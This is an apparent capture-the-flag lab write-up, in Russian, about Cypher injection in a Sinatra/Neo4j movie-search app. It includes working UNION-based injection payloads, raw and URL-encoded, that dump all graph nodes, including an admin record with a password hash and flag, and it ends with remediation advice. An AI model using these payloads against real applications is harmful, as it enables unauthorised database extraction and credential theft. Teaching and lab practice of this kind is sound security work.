# Cinema — writeup

**Скоуп:** `cinema.standalone.stf` · `10.124.249.27`

**Стек:** Sinatra (Ruby 3.2.3) · WEBrick 1.8.1 · Neo4j (Cypher) · nginx/1.24.0

**Задание:** получить данные из базы приложения, предоставить флаг из записи администратора.


### 1. Разведка

![Стартовая страница Cinema](images/01-initial-page.png)
Приложение — кино-каталог с поиском. Поле поиска отправляет запрос:

    GET /api/search_similar?q=<запрос>

При вводе кириллицы или спецсимволов в ответе появляется ошибка:

    "search_results": "error in substitution of the parameter MATCH (m:Movie)"
![Ошибка Cypher при вводе спецсимволов](images/02-neo4j-error.png)

Это указывает на то, что пользовательский ввод **конкатенируется в Cypher-запрос**, а не передаётся как параметр.


Дополнительно:
- Сервер: `WEBrick/1.8.1 (Ruby/3.2.3/2024-01-18)` — видно по ошибкам.
- Фреймворк: Sinatra.
- БД: Neo4j (язык запросов — Cypher).

### 2. Уязвимость

**Cypher Injection** через параметр `q`. Ввод попадает в строку запроса без экранирования.

Схема графа (получена через `keys(n)` и `type(r)`):

    User -[:CREATED]-> Movie -[:IN_GENRE]-> Genre
    Director -[:DIRECTED]-> Movie
    Actor -[:ACTED_IN]-> Movie

### 3. Эксплуатация

Cайт со пайлодами и poc для Cypher Injection https://pentester.land/blog/cypher-injection-cheatsheet/#8-practice

Payload для извлечения всех свойств всех узлов:

    ' RETURN 1 as x UNION MATCH (n) RETURN properties(n) as x //

URL-encoded:

    GET /api/search_similar?q=%27%20RETURN%201%20as%20x%20UNION%20MATCH%20%28n%29%20RETURN%20properties%28n%29%20as%20x%20%2F%2F%0A

![Пайлод labels через keys(n)](images/03-cypher-labels.png)
![ВЫвод labels через keys(n)](images/04-cypher-labels_results.png)


Payload 2 для разведки структуры узлов— вытаскиваем имена свойств: 

    GET /api/search_similar?q='//RETURN//1//as//x//UNION//MATCH//(n)//RETURN//DISTINCT//keys(n)//AS//x// HTTP/1.1
![Отправка payload с keys(n)](images/05-cypher-labels_results.png)


Payload 3 чтобы получить значение флага: 

    GET /api/search_similar?q=' RETURN 1 as x UNION MATCH (n) RETURN properties(n) as x // \n

URL-encoded:

    GET /api/search%5Fsimilar?q='%20RETURN%201%20as%20x%20UNION%20MATCH%20(n)%20RETURN%20properties(n)%20as%20x%20//%20%5Cn%0A HTTP/1.1
![ВЫвод юююю через keys(n)](images/06-cypher-labels_results.png)

### 4. Результат

В ответе — объект пользователя `admin` с полем `Flag`:

    {
      "password": "5f4dcc3b5aa765d61d8327deb882cf99",
      "is_active": true,
      "id": "1",
      "isAdmin": "True",
      "Login": "admin",
      "Flag": "52f432c1-f819-425d-a997-ebbfba595976"
    }

**Флаг:** `52f432c1-f819-425d-a997-ebbfba595976`

### 5. Исправление

- Использовать **параметризованные запросы** Cypher (`$q` вместо конкатенации).
- Валидировать и экранировать пользовательский ввод.
- Ограничить права пользователя БД, от имени которого выполняется запрос.

---

## Ссылки

- Cypher Injection cheatsheet: https://pentester.land/blog/cypher-injection-cheatsheet/